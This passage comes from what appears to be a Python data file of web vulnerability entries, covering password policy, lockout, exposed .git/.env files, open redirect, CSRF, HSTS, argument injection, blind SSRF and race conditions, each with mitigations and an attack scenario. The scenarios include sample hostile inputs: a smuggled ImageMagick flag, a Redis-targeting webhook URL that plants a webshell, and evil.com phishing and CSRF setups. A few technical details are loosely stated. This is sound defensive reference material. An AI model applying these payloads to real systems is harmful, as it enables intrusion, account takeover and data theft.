            "and may match thousands of accounts in any large user base. Weak admin passwords on "
            "back-office systems lead to full administrative compromise."
        ),
        "mitigations": [
            "Enforce minimum length of 12 characters; allow up to 64+ characters",
            "Reject passwords appearing in HaveIBeenPwned breach lists (use the k-anonymity API)",
            "Reject passwords matching common dictionary words and the user's own profile data",
            "Allow but don't require special characters; allow spaces and Unicode",
            "Show password strength meters and breach status feedback to guide users to strong choices",
        ],
        "cwe_ids": ["CWE-521"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A SaaS app allows passwords as short as 6 characters with no complexity rules. An attacker "
            "scrapes 50,000 user emails and runs password spraying with the top 10 common passwords. "
            "1,200 accounts authenticate successfully — many with passwords like '123456' or 'password' — "
            "all without triggering rate limits as each attempt is a different account."
        ),
        "references": [
            "https://pages.nist.gov/800-63-3/sp800-63b.html",
        ],
        "tags": ["password-policy", "authentication", "brute-force", "web"],
    },
    {
        "slug": "no-account-lockout",
        "title": "Lack of Account Lockout / Throttling",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "description": (
            "Authentication endpoints without account lockout or login throttling enable unlimited "
            "brute-force attempts against any user account. While IP-based rate limiting helps, attackers "
            "rotating through residential proxy networks (Bright Data, Oxylabs) can defeat IP throttling. "
            "Per-account lockout (after N failed attempts within a window) is the canonical control, "
            "but must be balanced against the DoS risk of attacker-induced lockouts."
        ),
        "impact": (
            "Without lockout, any authentication endpoint becomes a passive brute-force surface. With "
            "rotating proxies, attackers can perform millions of attempts per day against high-value "
            "accounts. Combined with weak password policies, full account compromise is reliable. "
            "Even slow attacks (1 attempt/minute over weeks) eventually succeed against weak passwords."
        ),
        "mitigations": [
            "Implement progressive delays after failed attempts (1s, 2s, 4s, 8s, etc.) per account",
            "Apply temporary lockout (15-30 minutes) after 5-10 consecutive failures",
            "Require CAPTCHA after a threshold to defeat automated attacks",
            "Use device-based trust to skip lockout for known good devices",
            "Alert on unusual failed login patterns and offer voluntary 2FA prompts to targeted accounts",
        ],
        "cwe_ids": ["CWE-307"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A small business CRM has no account lockout. An attacker targets the admin account with "
            "a residential proxy network rotating IPs every request, attempting 10,000 passwords per "
            "hour. After 36 hours, they crack the admin password 'CompanyName2023' and access all "
            "customer records."
        ),
        "references": [
            "https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks",
        ],
        "tags": ["lockout", "brute-force", "throttling", "authentication", "web"],
    },
    {
        "slug": "missing-security-txt",
        "title": "Missing security.txt / No Vulnerability Disclosure Policy",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Low",
        "platform_tags": ["web"],
        "description": (
            "RFC 9116 defines /.well-known/security.txt as a standard location for organizations to "
            "publish vulnerability disclosure contact information. The absence of this file (and a "
            "broader vulnerability disclosure policy) means security researchers who discover "
            "vulnerabilities have no clear reporting channel. This often results in either silent "
            "discovery, public disclosure, or sale on dark markets — outcomes that increase real-world "
            "risk relative to coordinated disclosure."
        ),
        "impact": (
            "Lack of clear reporting channels delays remediation of discovered vulnerabilities and "
            "can lead to public disclosure or offensive use before the organization is aware. While "
            "not directly exploitable, this is a maturity indicator that often correlates with "
            "broader security program weaknesses."
        ),
        "mitigations": [
            "Publish a security.txt file at /.well-known/security.txt per RFC 9116",
            "Include Contact, Expires, Encryption, Acknowledgments, and Policy fields",
            "Establish a documented vulnerability disclosure policy (VDP) with response SLAs",
            "Consider running a public or private bug bounty program (HackerOne, Bugcrowd)",
            "Monitor and respond to incoming reports promptly to maintain researcher relationships",
        ],
        "cwe_ids": [],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A researcher discovers an SSRF in a SaaS product but cannot find a security contact. "
            "After tweets and DMs go unanswered for 90 days, they post a public technical writeup "
            "with a working PoC. The vulnerability is exploited by multiple threat actors before "
            "the company patches three weeks later."
        ),
        "references": [
            "https://www.rfc-editor.org/rfc/rfc9116.html",
            "https://securitytxt.org/",
        ],
        "tags": ["security-txt", "vdp", "disclosure", "web"],
    },
    {
        "slug": "exposed-git-repository",
        "title": "Exposed .git Repository",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Publicly accessible /.git/ directories on production web servers expose the entire source "
            "code history, including any sensitive data ever committed. Attackers use tools like "
            "GitTools, git-dumper, and dvcs-ripper to download the repository structure and reconstruct "
            "files. Even after secrets are 'removed' in a later commit, they remain accessible in git "
            "history. This misconfiguration most often arises when web roots include the project's git "
            "directory due to deployment via git pull on the server."
        ),
        "impact": (
            "Exposed .git repositories typically leak the full application source code (enabling "
            "vulnerability discovery and intellectual property theft), historical commits with credentials "
            "(API keys, database passwords, OAuth secrets), internal documentation, and developer "
            "comments that reveal architectural details. In bug bounty programs, exposed .git is a "
            "common high-severity finding."
        ),
        "mitigations": [
            "Configure web servers to deny access to /.git, /.svn, /.hg, /.bzr paths",
            "Use deployment workflows that copy build artifacts rather than git pull on production servers",
            "Audit production web roots for hidden directories during release",
            "Run regular external scans for /.git/HEAD and similar VCS exposure",
            "Rotate any secrets discovered in git history before assuming the repository is private",
        ],
        "cwe_ids": ["CWE-540", "CWE-200"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A developer deploys via `git pull` directly on production and the web root includes /.git. "
            "An attacker requests https://target.com/.git/HEAD (returns ref), then uses git-dumper to "
            "download the entire repository. They find a 2-year-old commit with AWS_SECRET_ACCESS_KEY "
            "and use it to access production S3 data."
        ),
        "references": [
            "https://github.com/internetwache/GitTools",
        ],
        "tags": ["git-exposure", "source-code", "credential-leak", "web"],
    },
    {
        "slug": "exposed-env-file",
        "title": "Exposed .env / Configuration File",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Configuration files (.env, .env.production, config.yml, application.properties, web.config, "
            "appsettings.json) frequently contain database connection strings, API keys, encryption "
            "secrets, OAuth client credentials, and SMTP credentials. When these files are accessible "
            "via the web — due to misconfigured web root, Apache/Nginx serving hidden files, or accidental "
            "deployment to public directories — attackers can directly download production secrets. "
            "Automated scanners continuously probe common config file paths against new domains."
        ),
        "impact": (
            "Direct download of production credentials enables immediate database compromise, cloud "
            "account access, third-party service abuse (sending spam through SMTP, draining API quotas), "
            "and complete application takeover via leaked encryption keys. Recovery requires rotating "
            "every secret listed in the file, which can be operationally expensive."
        ),
        "mitigations": [
            "Configure web servers to deny access to dotfiles and config file extensions",
            "Store .env files outside the web-accessible directory tree",
            "Use a secrets management system (Vault, AWS Secrets Manager) instead of file-based config",
            "Add .env to .gitignore in addition to deny rules in the web server",
            "Run continuous external scans for /.env, /config.json, /web.config exposure",
        ],
        "cwe_ids": ["CWE-540", "CWE-538"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A Laravel application is deployed with the .env file in the public web root due to a "
            "misconfigured DocumentRoot. An attacker requests https://target.com/.env and downloads "
            "DB_PASSWORD, MAIL_PASSWORD, AWS_ACCESS_KEY_ID, STRIPE_SECRET, and APP_KEY. Within an hour "
            "the database is dumped and Stripe API is used for fraudulent refunds."
        ),
        "references": [
            "https://laravel.com/docs/11.x/configuration#environment-configuration",
        ],
        "tags": ["env-exposure", "credential-leak", "configuration", "web"],
    },
    {
        "slug": "open-redirect-classic",
        "title": "Open Redirect",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Open redirect vulnerabilities exist when an application redirects users to a URL specified "
            "by user input without validating the destination. Common patterns include /login?next=URL, "
            "/redirect?url=URL, or /out?to=URL. While the redirect itself is not directly harmful, "
            "open redirects facilitate phishing (the link appears to come from the trusted domain), "
            "OAuth token theft (attackers manipulate redirect_uri-adjacent endpoints), and SSO bypass "
            "in federated authentication flows."
        ),
        "impact": (
            "Open redirects boost phishing success rates by leveraging the trust users place in "
            "legitimate domains. They are commonly used to bypass URL-based reputation filters in "
            "email security gateways. Combined with OAuth flows, they can enable token leakage. "
            "Bug bounty programs treat open redirects as low-severity standalone but high-severity "
            "when combined with SSO or OAuth flows."
        ),
        "mitigations": [
            "Use a strict allowlist of permitted redirect destinations",
            "Use indirect references (numeric IDs that map server-side to URLs) instead of accepting full URLs",
            "If accepting URLs, restrict to relative paths or specific subdomains of the application",
            "Display an interstitial confirmation page when redirecting to external domains",
            "Validate the URL parses correctly and the host matches the allowlist",
        ],
        "cwe_ids": ["CWE-601"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "A login page accepts /login?next=URL and redirects after success. An attacker sends a "
            "phishing email: 'Your account is locked, log in here: https://bank.com/login?next=https://bank-secure-login.evil.com'. "
            "The user logs in (real bank), is redirected to the attacker's clone site, and re-enters "
            "their credentials thinking it's a session timeout."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Unvalidated_Redirects_and_Forwards_Cheat_Sheet",
        ],
        "tags": ["open-redirect", "phishing", "redirect", "web"],
    },
    {
        "slug": "session-token-in-url",
        "title": "Session Token Exposed in URL",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Applications that include session identifiers in URL query parameters (e.g., ?sessionid=ABC123) "
            "expose them in browser history, web server access logs, CDN logs, Referer headers sent to "
            "third-party resources (analytics, fonts, ads), shared bookmarks, and anywhere URLs are "
            "logged. Even with HTTPS the URL itself appears in logs. Old PHP sessions used PHPSESSID in "
            "URL when cookies were disabled, and some legacy applications still do."
        ),
        "impact": (
            "Session tokens leaked through URLs grant the attacker the same access as the original user. "
            "Common leak vectors include log breaches, analytics provider compromise, and historical "
            "browser cache. Tokens shared via copy-paste of URLs (in email, chat, support tickets) can "
            "spread far beyond the original user."
        ),
        "mitigations": [
            "Always transmit session identifiers via HttpOnly secure cookies, not URL parameters",
            "Reject session tokens passed via query parameters at the framework level",
            "Audit existing applications for url_rewrite-style session passing and disable it",
            "Configure PHP with session.use_only_cookies = 1 and session.use_trans_sid = 0",
            "Train developers and product teams not to paste URLs containing tokens into any chat or document",
        ],
        "cwe_ids": ["CWE-598"],
        "owasp_refs": ["A07:2021"],
        "cve_ids": [],
        "scenario": (
            "A SaaS app uses URL-based sessions: https://app.com/dashboard?sid=ABC123. A user copies "
            "the URL into a Slack support channel asking for help. Other team members and Slack admins "
            "click the link, gaining access to the original user's session. The token also appears in "
            "Slack's data warehouse logs."
        ),
        "references": [
            "https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html",
        ],
        "tags": ["session", "url-exposure", "logging", "referer", "web"],
    },
    {
        "slug": "no-csrf-protection",
        "title": "Missing CSRF Protection on State-Changing Requests",
        "category_slug": "web",
        "parent_slug": "csrf",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Many web applications still rely solely on session cookies for authentication and don't "
            "implement CSRF tokens or SameSite cookie restrictions on state-changing requests. Any "
            "POST, PUT, DELETE, or PATCH request that mutates state is vulnerable: an attacker hosts a "
            "page that submits a form (or sends a fetch with credentials:include) to the target site, "
            "and the victim's browser sends the session cookie automatically — completing the action. "
            "Modern browsers default to SameSite=Lax which provides partial protection but should not "
            "be relied upon as the sole defense."
        ),
        "impact": (
            "CSRF on state-changing endpoints allows attackers to make any victim perform unauthorized "
            "actions: changing email/password, transferring funds, deleting accounts, modifying permissions. "
            "Combined with social engineering (a single click on a malicious link), the attack is highly "
            "effective. Account takeover via CSRF on email-change endpoints is a classic exploitation chain."
        ),
        "mitigations": [
            "Implement CSRF tokens (synchronizer pattern) on all state-changing requests",
            "Set SameSite=Strict (or Lax with caution) on session cookies",
            "Validate the Origin and Referer headers on state-changing requests",
            "Require re-authentication for sensitive actions (email change, password change)",
            "Use SameSite=None only with Secure flag and only when cross-site context is required",
        ],
        "cwe_ids": ["CWE-352"],
        "owasp_refs": ["A01:2021"],
        "cve_ids": [],
        "scenario": (
            "A bank's transfer endpoint POST /transfer doesn't use CSRF tokens and uses SameSite=None "
            "for legacy reasons. An attacker sends a phishing email with a link to evil.com containing "
            "a hidden form auto-submitting POST https://bank.com/transfer with the attacker's account "
            "as recipient. The victim clicks, is logged in, and unwittingly transfers $1000."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/csrf",
        ],
        "tags": ["csrf", "samesite", "authentication", "web"],
    },
    {
        "slug": "directory-listing-enabled",
        "title": "Directory Listing Enabled",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "Directory listing (autoindex) on web servers reveals the full contents of any directory "
            "without an index file. This exposes uploaded user content, backup files, log files, "
            "version control directories, build artifacts, and abandoned admin tools. Apache's mod_autoindex, "
            "Nginx's autoindex, and IIS Directory Browsing all default to off in modern installations but "
            "are commonly enabled accidentally during development and forgotten in production."
        ),
        "impact": (
            "Directory listings give attackers full visibility into uploaded files, naming conventions, "
            "and forgotten artifacts. Backup files (.bak, .old, .swp), log files containing sessions, "
            "and exposed development tools (phpMyAdmin, adminer.php) become trivially discoverable. "
            "User-uploaded files become enumerable, exposing privacy-sensitive content."
        ),
        "mitigations": [
            "Disable directory listing globally in web server configuration",
            "Place index files (index.html, index.php) in every directory served",
            "Audit web server configurations for autoindex/Indexes directives",
            "Use a default-deny approach to file access; explicitly whitelist served paths",
            "Run periodic scans for directory listings on subdomains and uncommon paths",
        ],
        "cwe_ids": ["CWE-548"],
        "owasp_refs": ["A05:2021"],
        "cve_ids": [],
        "scenario": (
            "A photo sharing app's /uploads/ directory has Apache autoindex enabled. An attacker "
            "browses https://app.com/uploads/ and sees thousands of user-uploaded photos with "
            "predictable filenames. They download all of them via wget -r, exposing private photos "
            "users believed were only shared with selected friends."
        ),
        "references": [
            "https://owasp.org/www-community/Improper_Error_Handling",
        ],
        "tags": ["directory-listing", "autoindex", "information-disclosure", "web"],
    },
    {
        "slug": "ssl-mixed-content",
        "title": "Mixed Content (HTTPS Page Loading HTTP Resources)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web", "browser"],
        "description": (
            "Mixed content occurs when an HTTPS page loads sub-resources (scripts, stylesheets, images, "
            "iframes, fonts) over HTTP. Active mixed content (scripts, stylesheets) is blocked by modern "
            "browsers because it can compromise the page's security. Passive mixed content (images, "
            "media) is often warned about but loaded. Attackers in MITM positions can modify HTTP "
            "responses to inject malicious scripts when active mixed content is allowed via "
            "older browsers, exceptions, or HTTP iframes."
        ),
        "impact": (
            "Active mixed content allows MITM attackers to fully compromise the secure page by injecting "
            "JavaScript via the unencrypted resource. Passive mixed content can leak referrer information "
            "and enable subtle attacks (replacing imagery to deceive users, leaking via image URLs). "
            "Mixed content also breaks the user's trust signal (browser shows downgraded padlock)."
        ),
        "mitigations": [
            "Use https:// or protocol-relative URLs (//) for all sub-resources",
            "Implement Content Security Policy with upgrade-insecure-requests directive",
            "Add Strict-Transport-Security (HSTS) header to enforce HTTPS",
            "Audit pages for http:// resource references using browser tools or Lighthouse",
            "Set Content-Security-Policy: block-all-mixed-content as defense-in-depth",
        ],
        "cwe_ids": ["CWE-311", "CWE-319"],
        "owasp_refs": ["A02:2021"],
        "cve_ids": [],
        "scenario": (
            "A banking page over HTTPS includes a tracking pixel from http://analytics.legacy.com/pixel.gif. "
            "An attacker on the user's coffee shop Wi-Fi MITMs the HTTP request and replaces the pixel "
            "response with HTML containing a <script> tag — but modern browsers block active mixed content. "
            "The attacker instead uses the HTTP image to track and confirm victim browsing patterns."
        ),
        "references": [
            "https://web.dev/what-is-mixed-content/",
        ],
        "tags": ["mixed-content", "https", "csp", "web"],
    },
    {
        "slug": "missing-hsts",
        "title": "Missing HTTP Strict Transport Security (HSTS)",
        "category_slug": "web",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["web"],
        "description": (
            "HTTP Strict Transport Security (HSTS) is a response header that instructs browsers to only "
            "connect to the host over HTTPS for a specified duration. Without HSTS, the user's first "
            "visit (typed URL or http link) connects via HTTP, allowing SSL stripping attacks (sslstrip, "
            "BetterCAP) where an attacker downgrades the connection and intercepts plaintext traffic. "
            "Even on HTTPS-default sites, the initial HTTP redirect is the vulnerable window."
        ),
        "impact": (
            "Missing HSTS enables SSL stripping attacks during the brief HTTP-to-HTTPS upgrade window. "
            "Public Wi-Fi, malicious access points, and ISPs in some jurisdictions can intercept "
            "credentials and session cookies during this window. Combined with hostname mismatches "
            "(www vs. non-www, subdomains), the attack window expands."
        ),
        "mitigations": [
            "Set Strict-Transport-Security: max-age=31536000; includeSubDomains; preload",
            "Submit the domain to the HSTS preload list (hstspreload.org) for first-visit protection",
            "Apply HSTS to all subdomains; ensure all subdomains support HTTPS",
            "Test HSTS deployment with SSLLabs, securityheaders.com, and Mozilla Observatory",
            "Combine with HTTP-to-HTTPS redirects at the edge using HTTP 301 with HSTS on the response",
        ],
        "cwe_ids": ["CWE-319"],
        "owasp_refs": ["A02:2021"],
        "cve_ids": [],
        "scenario": (
            "A bank doesn't set HSTS. A traveler in an airport connects to a fake 'Free WiFi' AP. "
            "They type 'mybank.com' and the browser issues HTTP, which the attacker's sslstrip "
            "intercepts and proxies to HTTPS upstream while serving HTTP to the user — capturing the "
            "username and password in plaintext as the user logs in."
        ),
        "references": [
            "https://owasp.org/www-project-secure-headers/#http-strict-transport-security",
        ],
        "tags": ["hsts", "ssl-strip", "headers", "web"],
    },

    # ── More variants ─────────────────────────────────────────────────────────
    {
        "slug": "command-injection-argument-injection",
        "title": "Argument Injection (CLI Flag Smuggling)",
        "category_slug": "web",
        "parent_slug": "command-injection",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "Argument injection occurs when user input is passed as a command-line argument to an "
            "external tool, and the input begins with a dash (-) that the tool interprets as a flag. "
            "Even when shell metacharacter injection is prevented (using execve-style invocation rather "
            "than shell), the attacker can inject CLI flags that change the tool's behavior. Classic "
            "examples: convert -resize taking --process to execute commands; openssl s_client trusting "
            "-cert; rsync's -e flag for arbitrary command execution; git's --upload-pack flag."
        ),
        "impact": (
            "Argument injection can achieve RCE in tools that have flags for arbitrary command execution "
            "(rsync -e, git --upload-pack, find -exec). It can read arbitrary files (curl --output, "
            "wget -O), exfiltrate data, or change tool behavior in ways that compromise security checks "
            "(openssl with attacker certificate). The defense gap is significant because shell escaping "
            "alone does not protect."
        ),
        "mitigations": [
            "Always pass user input after a -- terminator to prevent flag interpretation",
            "Validate user input against an allowlist before passing to any external command",
            "Use language-native libraries instead of shelling out to external CLI tools",
            "Reject input that begins with a dash or contains characters that could be flag-like",
            "Run external commands with restricted users and seccomp/AppArmor profiles",
        ],
        "cwe_ids": ["CWE-88", "CWE-77"],
        "owasp_refs": ["A03:2021"],
        "cve_ids": ["CVE-2017-1000117"],
        "scenario": (
            "A web app converts user-supplied images: subprocess.run(['convert', user_input, 'out.png']). "
            "An attacker submits user_input='-process input.txt'. ImageMagick interprets -process as a "
            "flag for module execution and runs the attacker's payload — bypassing the developer's "
            "assumption that no shell means no command injection."
        ),
        "references": [
            "https://www.sonarsource.com/blog/securing-developer-tools-argument-injection-in-vscode/",
        ],
        "tags": ["argument-injection", "command-injection", "cli", "web"],
    },
    {
        "slug": "ssrf-blind-via-webhooks",
        "title": "Blind SSRF via Application Webhooks",
        "category_slug": "web",
        "parent_slug": "ssrf",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "description": (
            "Blind SSRF occurs when the attacker can cause the server to make outbound requests but "
            "cannot directly observe the responses. Webhook configuration features — where users configure "
            "URLs that the application will POST to — are a common vector. Even without seeing responses, "
            "attackers can probe internal networks via timing differences, trigger internal actions (Redis, "
            "Memcached commands via gopher://), and exfiltrate data through DNS lookups (Burp Collaborator)."
        ),
        "impact": (
            "Blind SSRF enables internal port scanning, exploitation of internal services with no "
            "authentication (Redis, Elasticsearch, Memcached), and in some cases credential theft from "
            "cloud metadata endpoints. The lack of a direct response channel makes the attack stealthier "
            "and harder to detect than reflected SSRF."
        ),
        "mitigations": [
            "Validate webhook URLs against an allowlist or block RFC1918 and metadata IPs",
            "Use a dedicated egress proxy with strict allowlist for outbound webhook delivery",
            "Resolve URLs at delivery time and verify the IP is not internal (handle DNS rebinding)",
            "Run webhook delivery in an isolated network segment without internal connectivity",
            "Monitor for webhook delivery to unusual IPs and alert on internal IP destinations",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["A10:2021"],
        "cve_ids": [],
        "scenario": (
            "An attacker registers a webhook URL: http://internal-redis.internal:6379/config%20set%20dir%20/var/www/. "
            "The application makes a POST to that URL when an event occurs. While the response isn't shown, "
            "the gopher-style payload causes Redis to write a webshell into the web root, achieving RCE "
            "via blind SSRF + Redis exploitation."
        ),
        "references": [
            "https://portswigger.net/web-security/ssrf/blind",
        ],
        "tags": ["ssrf", "blind", "webhook", "redis", "web"],
    },
    {
        "slug": "race-condition-toctou",
        "title": "Race Condition — TOCTOU (Time-of-Check / Time-of-Use)",
        "category_slug": "web",
        "parent_slug": "race-condition",
        "severity": "High",
        "platform_tags": ["web"],
        "description": (
            "TOCTOU race conditions occur when an application checks a condition (the user has sufficient "
            "balance, the file path is safe, the username is available) and then acts on the assumption "
            "the condition still holds — but between check and use, the underlying state can change. "
            "In web applications, this manifests as concurrent requests exploiting non-atomic operations: "
            "double-spending in payment systems, race-redeeming gift cards, or claiming the same username "
            "twice across rapid requests."
        ),
        "impact": (
            "TOCTOU exploitation yields business logic violations: spending the same coupon twice, "
            "withdrawing the same balance from multiple concurrent requests, registering duplicate "
            "usernames, or bypassing rate limits by parallelism. Financial impact can be significant "
            "in payment, banking, and reward systems."
        ),
        "mitigations": [
            "Use database transactions with appropriate isolation level (SERIALIZABLE for critical paths)",
            "Use database-level constraints (unique indexes) to enforce invariants atomically",
            "Use SELECT ... FOR UPDATE to lock rows during read-modify-write sequences",
            "Use distributed locks (Redis Redlock, ZooKeeper) for cross-process coordination",
            "Test for race conditions using Burp Suite's Turbo Intruder or similar parallel-request tools",
        ],
        "cwe_ids": ["CWE-367", "CWE-362"],
        "owasp_refs": ["A04:2021"],
        "cve_ids": [],
        "scenario": (
            "A gift card redemption endpoint checks the card's balance, deducts it, then credits the user. "
            "An attacker sends 50 simultaneous redemption requests for a $100 card. 23 requests pass the "
            "balance check before any deduction completes — the attacker's account receives $2300 in "
            "credit from a single $100 card."
        ),
        "references": [
            "https://portswigger.net/research/turbo-intruder-race-conditions",
        ],
        "tags": ["race-condition", "toctou", "concurrency", "business-logic", "web"],
    },
]
